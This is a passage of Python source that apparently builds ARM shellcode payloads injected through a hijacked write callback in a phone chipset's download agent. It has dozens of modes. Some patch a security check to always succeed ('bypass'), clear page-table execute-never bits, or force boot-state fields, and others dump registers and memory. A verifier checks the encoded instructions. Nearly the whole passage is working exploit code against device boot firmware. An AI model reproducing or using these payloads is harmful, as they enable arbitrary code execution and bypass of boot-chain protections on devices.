            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode == "setmsgptr":
        # diagnostic: point the DA2 error/message buffer pointer [0x400674C4] at
        # the DA1's log buffer pointer [0x2D1034] (ldr r1,[0x2D1034]), so the
        # dispatcher's CMD:END <message> %s prints the DA1's own log text (the
        # DA1 cmd_boot_to failure message).  11 code + 3 lits + 3 header = 68 B.
        lits = [REAL_WRITE, 0x400674C4, 0x2D1034]
        l_real, l_err, l_log = entry + 44, entry + 48, entry + 52
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),       # ldr ip, [pc, #0x14]  REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]
            ldr_lit(0, entry + 24, l_err),         # ldr r0, [pc, #0x10]  0x400674C4
            ldr_lit(1, entry + 28, l_log),         # ldr r1, [pc, #0x10]  0x2D1034
            0xE5911000,                            # ldr r1, [r1]
            0xE5801000,                            # str r1, [r0]
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "mmufix":
        # DA2 MMU fix: its 0x00000000-0x40000000 chunk (the DA1 image + heap) is
        # mapped with AttrIndx 0 = MAIR[0] = 0x00 (Device-nGnRnE) when
        # 0x40000d10 calls mmu_map(0, 0, 0x40000000, 0x1000000): the LPAE entry at
        # 0x400673c0 is 0x00000401.  AttrIndx 1 (MAIR[1] = 0x44, Normal
        # non-cacheable, like the DA2's own chunks at 0x40000000/0x80000000) means
        # the entry becomes 0x00400405 (0x00400401 | 4: the builder ORs bit 22 from
        # the flags 0x1000000 too, keep it) -> unaligned LDR/LDRD in DA1 code no longer
        # faults.  Then TLBIALL (mcr p15,0,r0,c8,c7,0; operand ignored).
        # 11 code + 3 lits + 3 header = 68 B.
        lits = [REAL_WRITE, 0x400673C0, 0x00400405]
        l_real, l_ent, l_val = entry + 44, entry + 48, entry + 52
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),       # ldr ip, =REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]
            ldr_lit(0, entry + 24, l_ent),         # ldr r0, =0x400673C0
            ldr_lit(1, entry + 28, l_val),         # ldr r1, =0x00000405
            0xE5801000,                            # str r1, [r0]
            0xEE080F17,                            # mcr p15,0,r0,c8,c7,0  TLBIALL
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "mmufix2":
        # DA2 MMU fix, corrected (the 3cu silence = fetch from the DA1 chunk):
        # the 0x00000000-0x40000000 chunk's LPAE descriptors at 0x400673c0 are
        #   low  0x00000401 (AttrIndx 0 = MAIR[0] 0x00 Device-nGnRnE)
        #   high 0x00400000 (bit 54 = XN: flags 0x1000000 -> bit 22 of the high
        #        word) -> the DA1 code is XN in the DA2's page tables, so the
        #        `blx r2` to 0x201244 prefetch-aborts -> silence (3cs/3ct/3cu).
        # Rewrite: low = 0x00000405 (AttrIndx 1 = MAIR[1] 0x44 Normal NC, no
        # stray bit 22 - old mmufix wrote 0x00400405 = +0x400000 in OA!), high
        # = 0 (XN cleared), then TLBIALL (a stale 0-1GB TLB entry may exist:
        # kmain read the DA1 param block at 0x2dd768).  The L1 table is in the
        # DA2's Normal NC chunk, so no cache clean is needed.
        # 13 code + 1 lit + 3 header = 68 B (13 executed words, the cap).
        lits = [REAL_WRITE]
        l_real = entry + 52
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),       # ldr ip, [pc, #0x1c] REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]
            0xE30703C0,                            # movw r0, #0x73c0
            0xE3440006,                            # movt r0, #0x4006   r0=0x400673c0
            0xE3001405,                            # movw r1, #0x405
            0xE3A02000,                            # mov r2, #0
            0xE8800006,                            # stmia r0, {r1, r2}  low=0x405, high=0
            0xEE080F17,                            # mcr p15,0,r0,c8,c7,0  TLBIALL
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "mmufix3":
        # XN-only variant of mmufix2 (3cv/3cw: changing both words killed the
        # DA2 right after the round; 3ce's old mmufix kept the high word):
        # write ONLY the high word 0 at 0x400673c4 (clear bit 54 = XN), keep
        # the low word 0x00000401 (AttrIndx 0 = Device-nGnRnE), TLBIALL.
        # 12 code + 1 lit + 3 header = 64 B.
        lits = [REAL_WRITE]
        l_real = entry + 48
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),       # ldr ip, [pc, #0x18] REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]
            0xE30703C4,                            # movw r0, #0x73c4
            0xE3440006,                            # movt r0, #0x4006   r0=0x400673c4
            0xE3A01000,                            # mov r1, #0
            0xE5801000,                            # str r1, [r0]       high word = 0
            0xEE080F17,                            # mcr p15,0,r0,c8,c7,0  TLBIALL
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "iciflash":
        # ICIALLU + DSB + ISB (invalidate the I-cache and synchronise) after
        # the L1 switch, in case stale I-cache lines block the DA1 fetch.
        # 10 code + 1 lit = 11 words = 56 B payload.
        lits = [REAL_WRITE]
        l_real = entry + 40
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]            repair
            ldr_lit(12, entry + 16, l_real),       # ldr ip, =REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]        restore
            0xEE070F9A,                            # mcr p15,0,r0,c7,c10,4   DSB
            0xEE070F15,                            # mcr p15,0,r0,c7,c5,0    ICIALLU
            0xEE070F95,                            # mcr p15,0,r0,c7,c5,4    ISB
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "tlbiis":
        # DSB + TLBIALLIS (inner shareable) + ISB — alternative TLB flush in
        # case the DA runs at a level where TLBIALL (c8,c7,0) is not enough.
        # 10 code + 1 lit = 11 words = 56 B payload.
        lits = [REAL_WRITE]
        l_real = entry + 40
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]            repair
            ldr_lit(12, entry + 16, l_real),       # ldr ip, =REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]        restore
            0xEE070F9A,                            # mcr p15,0,r0,c7,c10,4   DSB
            0xEE080F13,                            # mcr p15,0,r0,c8,c3,0    TLBIALLIS
            0xEE070F95,                            # mcr p15,0,r0,c7,c5,4    ISB
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "cpsr":
        # read CPSR (mode bits) and strb it into the CMD:START xml tail
        # (--word = dst, default 0x4004E5C0) — shows the DA's exception mode.
        # 11 code + 1 lit = 12 words = 60 B payload.
        dst = DATA29 if DATA29 else 0x4004E5C0
        lits = [REAL_WRITE]
        l_real = entry + 44
        code = [
            0xE286300C,                            # add r3, r6, #0xc
            0xE593C000,                            # ldr ip, [r3]
            0xE583C004,                            # str ip, [r3, #4]
            0xE58C3000,                            # str r3, [ip]            repair
            ldr_lit(12, entry + 16, l_real),       # ldr ip, =REAL_WRITE
            0xE589C004,                            # str ip, [sb, #4]        restore
            0xE3000000 | (((dst >> 12) & 0xF) << 16) | (0 << 12) | (dst & 0xFFF),      # movw r0, lo
            0xE3400000 | (((dst >> 28) & 0xF) << 16) | (0 << 12) | ((dst >> 16) & 0xFFF),  # movt r0, hi
            0xE10F2000,                            # mrs r2, cpsr
            0xE5C02000,                            # strb r2, [r0]
            0xE12FFF1E,                            # bx lr
        ]
    elif mode == "dcimvac":
        # clean + invalidate ONE data-cache line by MVA (--dst = address):
        # mcr p15,0,r0,c7,c14,1.  The DA2 runs with caches ON (0x400009a4
        # enables the MMU, then tail-calls 0x4000023c cache_enable(3)) and its
        # page-table walks use TTBCR IRGN0/ORGN0 = WBWA (cacheable), while
        # the table writes are Normal NC stores: the walker keeps reading a
        # stale cached L1/L2 line until it is cleaned.
        # 10 code + 1 lit = 11 words = 56 B payload.
        addr = DST29
        lits = [REAL_WRITE]
        l_real = entry + 40
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]            repair
            ldr_lit(12, entry + 16, l_real),      # ldr ip, =REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore
            0xE3000000 | (((addr >> 12) & 0xF) << 16) | (0 << 12) | (addr & 0xFFF),      # movw r0, lo
            0xE3400000 | (((addr >> 28) & 0xF) << 16) | (0 << 12) | ((addr >> 16) & 0xFFF),  # movt r0, hi
            0xEE070F3E,                           # mcr p15,0,r0,c7,c14,1   DCCIMVAC
            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode in ("mrcbyte", "mrcbyte3"):
        # read a CP15 register (--word = the MRC instruction, e.g. 0xEE112F10
        # = mrc p15,0,r2,c1,c0,0 SCTLR) and strb the low byte (mrcbyte3: byte
        # 3, value >> 24) into --dst (TM 0x4004E5C0), visible in the next
        # CMD:START xml.  11/12 code + 1 lit = 48/52 B payload.
        dst = DST29
        mrc = DATA29 or 0xEE112F10
        lits = [REAL_WRITE]
        l_real = entry + (44 if mode == "mrcbyte" else 48)
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]            repair
            ldr_lit(12, entry + 16, l_real),      # ldr ip, =REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore
            0xE3000000 | (((dst >> 12) & 0xF) << 16) | (0 << 12) | (dst & 0xFFF),      # movw r0, lo
            0xE3400000 | (((dst >> 28) & 0xF) << 16) | (0 << 12) | ((dst >> 16) & 0xFFF),  # movt r0, hi
            mrc,                                  # mrc p15,0,r2,cX,cY,opc2
        ]
        if mode == "mrcbyte3":
            code += [0xE1A02C22]                  # mov r2, r2, lsr #24
        code += [
            0xE5C02000,                           # strb r2, [r0]
            0xE12FFF1E,                           # bx lr                   -> 0x4000a688
        ]
    elif mode == "flush29":
        # code-cache flush round (same 68 B hijack window, no data word):
        # the DA2 enables MMU/caches after init (mcr p15 c1/c2/c3/c8 around
        # 0x400007d4+) and flushes its own code writes with c7,c14,1 / c7,c5,0
        # (0x400003cc..0x40000454), so the 4 B writes to 0x400023c0.. are not
        # visible to the fetch until the D lines are cleaned and the I-cache
        # invalidated (seen in run 3az: the stock handler answered).
        # code (12): repair 4, restore [sb+4] (ldr ip lit + str) 2, ldr r0 =
        #            0x400023c0, c7,c14,1 (clean+inv D line by MVA), add r0,#0x20,
        #            c7,c14,1, c7,c5,0 (ICIALLU), bx lr
        # literals (2): REAL_WRITE, 0x400023c0.   3 + 12 + 2 = 17 words = 68 B.
        lits = [REAL_WRITE, 0x400023C0]
        l_real, l_addr = entry + 48, entry + 52
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),      # ldr ip, [pc, #0x2c]  REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]
            ldr_lit(0, entry + 24, l_addr),       # ldr r0, [pc, #0x28]  0x400023c0
            0xEE070F3E,                           # mcr p15,0,r0,c7,c14,1
            0xE2800020,                           # add r0, r0, #0x20
            0xEE070F3E,                           # mcr p15,0,r0,c7,c14,1
            0xEE070F15,                           # mcr p15,0,r0,c7,c5,0
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "flush29d":
        # flush29 with the clean address taken from --dst (rounded to 0x20):
        # clean+invalidate 2 lines (0x4000a5e0, 0x4000a600) for the dispatcher
        # code patches.
        addr = DST29 & ~0x1F
        lits = [REAL_WRITE, addr]
        l_real, l_addr = entry + 48, entry + 52
        code = [
            0xE286300C, 0xE593C000, 0xE583C004, 0xE58C3000,
            ldr_lit(12, entry + 16, l_real),
            0xE589C004,
            ldr_lit(0, entry + 24, l_addr),
            0xEE070F3E,
            0xE2800020,
            0xEE070F3E,
            0xEE070F15,
            0xE12FFF1E,
        ]
    elif mode == "patchcpy29f":
        # patchcpy29 + code-cache flush: the DA2 enables the MMU/caches after
        # init (mcr p15 c1/c2/c3/c8 at 0x400007d4+, and it flushes code writes
        # itself with c7,c10,4 + c7,c5,0), so a 4 B code write needs a D-cache
        # clean (line by MVA, r0 = dst) and an I-cache invalidate.
        # 13 executed code words (the R1 limit): repair 4, restore 2,
        # ldr r0 = dst, add r1 = &data, ldm, stm, clean, ic inv, bx lr.
        lits = [REAL_WRITE, DST29]
        l_real, l_dst = entry + 44, entry + 48
        l_data = entry + 52
        code = [
            0xE286300C,                           # add r3, r6, #0xc
            0xE593C000,                           # ldr ip, [r3]
            0xE583C004,                           # str ip, [r3, #4]
            0xE58C3000,                           # str r3, [ip]
            ldr_lit(12, entry + 16, l_real),      # ldr ip, [pc, #0x14]
            0xE589C004,                           # str ip, [sb, #4]
            ldr_lit(0, entry + 24, l_dst),        # ldr r0, [pc, #0x10]
            add_pc(1, entry + 28, l_data),        # add r1, pc, #0x10
            0xE8910004,                           # ldmia r1, {r2}
            0xE8800004,                           # stmia r0, {r2}   [dst] = r2
            0xEE070F9A,                           # mcr p15,0,r0,c7,c10,4  clean line
            0xEE070F15,                           # mcr p15,0,r0,c7,c5,0   ic inv
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "patchforce":
        # 64 B patch stub = the 60 B patch stub + clearing the pending-reboot
        # struct field [0x400673e8+4] (only ever set by the SET-BOOT-MODE
        # handler 0x40006a3c) with ONE store: 0x400673ec = r6 - 0xE8, so
        # `str r0, [r6, #-0xe8]` writes the read callback's r0 (0 on success).
        # 13 ins = 52 B + 12 B header = 64 B payload.
        lits = []
        code = [
            0xE92D0003,                           # push {r0, r1}
            0xE286100C,                           # add r1, r6, #0xc       H = &size
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                  read handler body
            0xE50600E8,                           # str r0, [r6, #-0xe8]    0x400673ec = 0
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]        restore write cb
            0xE3A07000,                           # mov r7, #0              result 0 -> loop
            0xE8BD0003,                           # pop {r0, r1}
            0xE12FFF1C,                           # bx ip
        ]
    elif mode == "marker":
        # Diagnostic 4 (22:03: marker arrived via the reload path, but the
        # tail REAL_WRITE(saved r0, saved r1) wrote nothing -> dump the saved
        # args themselves).  Write a frame whose payload is the 8 bytes of the
        # pushed (r0, r1) pair (they sit at sp).  13 ins = 52 B + 12 = 64 B.
        lits = []
        code = [
            0xE92D0003,                           # push {r0, r1}
            0xE286300C,                           # add r3, r6, #0xc      H
            0xE593C000,                           # ldr r12, [r3]          C
            0xE58C3000,                           # str r3, [r12]          C[0] = H
            0xE309CAF0,                           # movw r12, #0x9af0
            0xE344C000,                           # movt r12, #0x4000      REAL_WRITE
            0xE589C004,                           # str r12, [sb, #4]      restore write cb
            0xE1A0000D,                           # mov r0, sp             &saved r0
            0xE3A01008,                           # mov r1, #8
            0xE12FFF3C,                           # blx r12                frame = r0/r1 bytes
            0xE8BD0003,                           # pop {r0, r1}
            0xE599C004,                           # ldr r12, [sb, #4]
            0xE12FFF1C,                           # bx r12
        ]
    elif mode == "marker3":
        # Diagnostic: after the [sb]+0 read of the 72 B handler body, write a
        # marker frame "CMD:NOTIFY-INIT-HW" (0x4004b005, 18 B) via REAL_WRITE —
        # shows whether the DA survived the read (dispatcher alive afterwards).
        # 13 ins = 52 B + 12 B header = 64 B.  r7 = 0 (loop flag); bx lr returns
        # to the dispatcher's CMD:END write caller (no write-cb restore).
        lits = []
        code = [
            0xE286100C,                           # add r1, r6, #0xc      H = &size
            0xE599C000,                           # ldr r12, [sb]          read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE12FFF3C,                           # blx r12                read handler body
            0xE309CAF0,                           # movw r12, #0x9af0
            0xE344C000,                           # movt r12, #0x4000      REAL_WRITE
            0xE30B0005,                           # movw r0, #0xb005
            0xE3440004,                           # movt r0, #0x4004       0x4004b005
            0xE3A01012,                           # mov r1, #0x12          18 B
            0xE12FFF3C,                           # blx r12                marker frame
            0xE3A07000,                           # mov r7, #0
            0xE12FFF1E,                           # bx lr
        ]
    elif mode == "peek2":
        # Diagnostic 5: after the [sb]+0 read call (handler frame -> 0x400023c8),
        # write the first 8 bytes of 0x400023c8 through REAL_WRITE — the host
        # log shows 704c2de910b08de2 iff the 72 B handler body landed there.
        # No push/pop (r12 is clobbered by the calls; the diag frame is out
        # before bx r12).  13 ins = 52 B + 12 B header = 64 B.
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc      H
            0xE599C000,                           # ldr r12, [sb]          read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE1A01003,                           # mov r1, r3             &size = H
            0xE12FFF3C,                           # blx r12                read handler frame
            0xE309CAF0,                           # movw r12, #0x9af0
            0xE344C000,                           # movt r12, #0x4000      REAL_WRITE
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000
            0xE3A01008,                           # mov r1, #8
            0xE12FFF3C,                           # blx r12                8 bytes from 0x400023c8
            0xE12FFF1C,                           # bx r12
        ]
    else:  # bypass
        # repair + mov r7,#0 (first command's handler still returns an error:
        # keep the loop) + patch *(0x40007cf0) = mov r0,#0 + restore write cb
        # + real write.  11 ins + 3 lits = 56 B -> 68 B payload; the 4 bytes
        # past 0x40 land on the next chunk's magic word (never read).
        lits = [PATCH_SITE, PATCH_NEW, REAL_WRITE]
        l_site, l_val, l_real = entry + 44, entry + 48, entry + 52
        code = [
            0xE286300C,                           # add r3, r6, #0xc    r3 = H
            0xE593C000,                           # ldr r12, [r3]       C
            0xE583C004,                           # str r12, [r3, #4]   H[1] = C
            0xE58C3000,                           # str r3, [r12]       C[0] = H
            0xE3A07000,                           # mov r7, #0          keep the loop
            ldr_lit(3, entry + 0x14, l_site),     # ldr r3, =PATCH_SITE
            ldr_lit(12, entry + 0x18, l_val),     # ldr r12, =PATCH_NEW
            0xE583C000,                           # str r12, [r3]       patch bmi -> mov r0,#0
            ldr_lit(12, entry + 0x20, l_real),    # ldr r12, =REAL_WRITE
            0xE589C004,                           # str r12, [sb, #4]   restore write cb
            0xE12FFF1C,                           # bx r12
        ]
    payload = struct.pack("<III", x, y, s) + struct.pack("<%dI" % len(code), *code) + struct.pack("<%dI" % len(lits), *lits)
    if mode == "patchcpy28":
        # the handler body rides in the payload (raw bytes, not executed)
        payload += open("brom_da_test/handler_x.bin", "rb").read()
    if mode in ("patchcpy29", "patchcpy29f"):
        payload += struct.pack("<I", DATA29)
    return payload, code, lits, entry


def verify(payload, mode, x, y, s, code, lits, entry):
    # words as they are in memory when the hijacked callback jumps to C:
    # C[0] = X, C[1] = Y = H, C[2] = S + 0xC, C[3] = C[4] = 0 (R zeroed), C[5] = S
    hdr = [x, y, s + 0xC, 0, 0, s]
    ok = True
    for w in hdr:
        d = dis(w)
        mn, _, ops = d.partition(" ")
        dst = ops.split(",")[0].strip()
        print(f"  header {w:08x}  {d}  (dst {dst})")
        if mn in ("b", "bl", "bx", "blx", "ldr", "str", "ldrb", "strb", "ldm", "stm",
                  "push", "pop", "cmp", "cmn", "tst", "teq"):
            ok = False
            print("    ^ not a plain data-processing word")
        noop_r0 = ops.strip() == "r0, r0, r0"   # andeq r0, r0, r0 leaves r0 unchanged
        if dst in ("r0", "r1", "pc", "lr", "sp") and not noop_r0:
            ok = False
            print("    ^ clobbers an argument/control register")
        if dst in ("r6", "sb", "sl", "r5", "r4"):
            ok = False
            print("    ^ clobbers a dispatcher register the stub reads")
    img = struct.pack("<6I", *hdr) + payload[0xC:]
    pool = entry + 4 * len(code)
    for i, w in enumerate(code):
        a = entry + 4 * i
        print(f"  {a:08x} {w:08x}  {dis(w, a)}")
    # literal pool: every ldr rd, [pc, #imm] must resolve to the wanted word
    for i, w in enumerate(code):
        if (w & 0x0FFF0000) == 0x059F0000:
            a = entry + 4 * i
            imm = w & 0xFFF
            got = struct.unpack("<I", img[(a - 0x40075400) + 8 + imm:(a - 0x40075400) + 12 + imm])[0]
            idx = (a + 8 + imm - pool) // 4
            print(f"  literal @{a + 8 + imm:08x}: {got:08x} (pool[{idx}] want {lits[idx]:08x})")
            ok = ok and 0 <= idx < len(lits) and got == lits[idx]
    if mode == "patchcpy28":
        # the add r1, pc, #imm target must be the handler body's address
        body = open("brom_da_test/handler_x.bin", "rb").read()
        for i, w in enumerate(code):
            if (w & 0x0FFF0000) == 0x028F0000 and (w & 0xF000) == 0x1000:
                rot = (w >> 8) & 0xF
                imm = w & 0xFF
                imm = imm if rot == 0 else ((imm >> (2 * rot)) | (imm << (32 - 2 * rot))) & 0xFFFFFFFF
                a = entry + 4 * i
                got = a + 8 + imm
                want = entry + 4 * len(code) + 4 * len(lits)
                print(f"  add r1, pc: target {got:08x} want {want:08x} body {len(body)} B "
                      f"ends {want + len(body):08x} ({4 * len(code) + 4 * len(lits) + len(body) + 12} B payload)")
                ok = ok and got == want and len(body) == 0x3C
    if mode == "bypass":
        try:
            d = open(DA_FILE, "rb").read()
            off = DA2_OFF + PATCH_SITE - 0x40000000
            old = struct.unpack("<I", d[off:off + 4])[0]
            print(f"  patch site {PATCH_SITE:08x}: DA has {old:08x} ({dis(old)}) "
                  f"-> {PATCH_NEW:08x} ({dis(PATCH_NEW)})")
            ok = ok and old == PATCH_OLD
        except OSError as e:
            print("  (cannot check DA_BR.bin:", e, ")")
    return ok


def main():
    global DST29, DATA29
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=("repair", "register", "patch", "patchfix", "patchfix2", "patchfix3", "patchfix4", "patchfix5", "patchfix6", "patchctl", "patchrd", "patchrd2", "patchrd3", "patchcpy", "patchcpy2", "patchcpy3", "patchcpy4", "patchcpy5", "patchcpy6", "patchcpy7", "patchcpy8", "patchcpy9", "patchcpy10", "patchcpy11", "patchcpy12", "patchcpy13", "patchcpy14", "patchcpy15", "patchcpy16", "patchcpy17", "patchcpy18", "patchcpy19", "patchcpy20", "patchcpy21", "patchcpy22", "patchcpy23", "patchcpy24", "patchcpy25", "patchcpy26", "patchcpy27", "patchcpy28", "patchcpy29", "patchcpy29f", "flush29", "flush29d", "setmsgptr", "mmufix", "mmufix2", "mmufix3", "patchforce", "marker", "marker3", "peek2", "bypass", "callusb", "calllog", "readback", "patchcpy29m", "readback2", "iciflash", "tlbiis", "cpsr", "dcimvac", "mrcbyte", "mrcbyte3"), default="repair")
    ap.add_argument("--hist-skip", action="store_true",
                    help="register mode: set [0x40067438] = C so FUN_40009088 (action history) returns early")
    ap.add_argument("--out", default="")
    ap.add_argument("--x", type=lambda v: int(v, 0), default=X)
    ap.add_argument("--y", type=lambda v: int(v, 0), default=Y)
    ap.add_argument("--s", type=lambda v: int(v, 0), default=S)
    ap.add_argument("--dst", type=lambda v: int(v, 0), default=DST29,
                    help="patchcpy29: destination address of the word")
    ap.add_argument("--word", type=lambda v: int(v, 0), default=DATA29,
                    help="patchcpy29: the 32-bit word to write at --dst")
    args = ap.parse_args()
    out = args.out or {"repair": "brom_da_test/l1_stub5_payload.bin",
                       "register": "brom_da_test/l1_stub6_payload.bin",
                       "bypass": "brom_da_test/l1_stub7_payload.bin",
                       "patch": "brom_da_test/l1_stub8_patch_payload.bin",
                       "patchfix": "brom_da_test/l1_stub12_patchfix_payload.bin",
                       "patchfix2": "brom_da_test/l1_stub13_patchfix2_payload.bin",
                       "patchfix3": "brom_da_test/l1_stub14_patchfix3_payload.bin",
                       "patchfix4": "brom_da_test/l1_stub15_patchfix4_payload.bin",
                       "patchfix5": "brom_da_test/l1_stub16_patchfix5_payload.bin",
                       "patchfix6": "brom_da_test/l1_stub17_patchfix6_payload.bin",
                       "patchctl": "brom_da_test/l1_stub18_patchctl_payload.bin",
                       "patchrd": "brom_da_test/l1_stub19_patchrd_payload.bin",
                       "patchrd2": "brom_da_test/l1_stub20_patchrd2_payload.bin",
                       "patchrd3": "brom_da_test/l1_stub21_patchrd3_payload.bin",
                       "patchcpy": "brom_da_test/l1_stub22_patchcpy_payload.bin",
                       "patchcpy2": "brom_da_test/l1_stub23_patchcpy2_payload.bin",
                       "patchcpy3": "brom_da_test/l1_stub24_patchcpy3_payload.bin",
                       "patchcpy4": "brom_da_test/l1_stub25_patchcpy4_payload.bin",
                       "patchcpy5": "brom_da_test/l1_stub26_patchcpy5_payload.bin",
                       "patchcpy6": "brom_da_test/l1_stub27_patchcpy6_payload.bin",
                       "patchcpy7": "brom_da_test/l1_stub28_patchcpy7_payload.bin",
                       "patchcpy8": "brom_da_test/l1_stub29_patchcpy8_payload.bin",
                       "patchcpy9": "brom_da_test/l1_stub30_patchcpy9_payload.bin",
                       "patchcpy10": "brom_da_test/l1_stub31_patchcpy10_payload.bin",
                       "patchcpy11": "brom_da_test/l1_stub32_patchcpy11_payload.bin",
                       "patchcpy12": "brom_da_test/l1_stub33_patchcpy12_payload.bin",
                       "patchcpy13": "brom_da_test/l1_stub34_patchcpy13_payload.bin",
                       "patchcpy14": "brom_da_test/l1_stub35_patchcpy14_payload.bin",
                       "patchcpy15": "brom_da_test/l1_stub36_patchcpy15_payload.bin",
                       "patchcpy16": "brom_da_test/l1_stub37_patchcpy16_payload.bin",
                       "patchcpy17": "brom_da_test/l1_stub38_patchcpy17_payload.bin",
                       "patchcpy18": "brom_da_test/l1_stub39_patchcpy18_payload.bin",
                       "patchcpy19": "brom_da_test/l1_stub40_patchcpy19_payload.bin",
                       "patchcpy20": "brom_da_test/l1_stub41_patchcpy20_payload.bin",
                       "patchcpy21": "brom_da_test/l1_stub42_patchcpy21_payload.bin",
                       "patchcpy22": "brom_da_test/l1_stub43_patchcpy22_payload.bin",
                       "patchcpy23": "brom_da_test/l1_stub44_patchcpy23_payload.bin",
                       "patchcpy24": "brom_da_test/l1_stub45_patchcpy24_payload.bin",
                       "patchcpy25": "brom_da_test/l1_stub46_patchcpy25_payload.bin",
                       "patchcpy26": "brom_da_test/l1_stub47_patchcpy26_payload.bin",
                       "patchcpy27": "brom_da_test/l1_stub48_patchcpy27_payload.bin",
                       "patchcpy28": "brom_da_test/l1_stub49_patchcpy28_payload.bin",
                       "patchcpy29": "brom_da_test/l1_stub50_patchcpy29_payload.bin",
                       "marker": "brom_da_test/l1_stub8_marker_payload.bin",
                       "mmufix2": "brom_da_test/l1_stub51_mmufix2_payload.bin",
                       "mmufix3": "brom_da_test/l1_stub52_mmufix3_payload.bin",
                       "peek2": "brom_da_test/l1_stub9_peek2_payload.bin",
                       "marker3": "brom_da_test/l1_stub10_marker3_payload.bin",
                       "callusb": "brom_da_test/l1_stub53_callusb_payload.bin",
                       "calllog": "brom_da_test/l1_stub54_calllog_payload.bin",
                       "readback": "brom_da_test/l1_stub55_readback_payload.bin",
                       "patchcpy29m": "brom_da_test/l1_stub56_patchcpy29m_payload.bin",
                       "readback2": "brom_da_test/l1_stub57_readback2_payload.bin",
                       "iciflash": "brom_da_test/l1_stub58_iciflash_payload.bin",
                       "tlbiis": "brom_da_test/l1_stub59_tlbiis_payload.bin",
                       "cpsr": "brom_da_test/l1_stub60_cpsr_payload.bin",
                       "dcimvac": "brom_da_test/l1_stub61_dcimvac_payload.bin",
                       "mrcbyte": "brom_da_test/l1_stub62_mrcbyte_payload.bin",
                       "mrcbyte3": "brom_da_test/l1_stub63_mrcbyte3_payload.bin"}[args.mode]
    DST29, DATA29 = args.dst, args.word
    payload, code, lits, entry = build(args.mode, args.x, args.y, args.s, args.hist_skip)
    print(f"[{args.mode}] payload {len(payload)} bytes (spill {len(payload) - 0xC})  "
          f"X={args.x:#x} Y={args.y:#x} S={args.s:#x}")
    ok = verify(payload, args.mode, args.x, args.y, args.s, code, lits, entry)
    limit = (0x74 if args.mode in ("patchcpy4", "patchcpy5") else
             0x80 if args.mode in ("patchcpy6", "patchcpy7") else
             0x50 if args.mode == "patchcpy8" else
             0x60 if args.mode in ("patchcpy9", "patchcpy10") else
             0x40 if args.mode == "patchcpy11" else
             0x50 if args.mode in ("patchcpy12", "patchcpy13") else
             0x48 if args.mode == "patchcpy14" else
             0x40 if args.mode == "patchcpy15" else
             0x44 if args.mode == "patchcpy16" else
             0x40 if args.mode == "patchcpy17" else
             0x48 if args.mode == "patchcpy18" else
             0x44 if args.mode == "patchcpy19" else
             0x44 if args.mode in ("patchcpy20", "patchcpy21", "patchcpy22", "patchcpy23") else
             0x44 if args.mode == "patchcpy24" else
             0x40 if args.mode == "patchcpy25" else
             0x44 if args.mode == "patchcpy26" else
             0x44 if args.mode == "patchcpy27" else
             0x80 if args.mode == "patchcpy28" else
             0x44 if args.mode in ("patchcpy29", "patchcpy29f", "flush29", "flush29d", "setmsgptr", "mmufix", "mmufix2", "mmufix3", "readback") else
